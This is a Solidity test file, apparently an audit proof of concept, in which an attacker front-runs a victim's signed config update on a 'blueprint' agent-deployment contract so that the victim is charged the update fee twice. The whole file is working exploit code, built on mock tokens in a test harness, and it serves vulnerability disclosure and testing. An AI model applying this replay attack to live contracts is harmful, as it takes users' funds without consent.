// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_420_L01_r1 is ExhibitHarness {
    address private constant ATTACKER = address(0xB0B);
    address private victim;

    function exploit() internal override {
        victim = vm.addr(0xA11CE);

        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _setupPayments();
        _fundVictim();

        (bytes32 pid, bytes32 requestID) = _createDeployment();

        string memory updatedConfig = "updated-config";
        bytes memory updateSig = _signUpdate(pid, updatedConfig);

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attacker front-runs with the victim's signature.
        vm.prank(ATTACKER);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, updatedConfig, updateSig
        );

        // Victim's original transaction also executes and charges again.
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, updatedConfig, updateSig
        );

        uint256 spent = beforeBal - mockToken.balanceOf(victim);
        assertEq(spent, 200e18, "victim should be charged twice");
    }

    function _setupPayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createDeployment() private returns (bytes32 pid, bytes32 requestID) {
        pid = keccak256("replay-project");
        string memory proposal = "proposal";
        string memory url = "https://example.com";

        (bytes memory createSig,) = generateSignature(pid, proposal, url);

        vm.prank(victim);
        requestID = blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), url, address(mockToken), createSig
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);
    }

    function _signUpdate(bytes32 pid, string memory cfg) private returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}
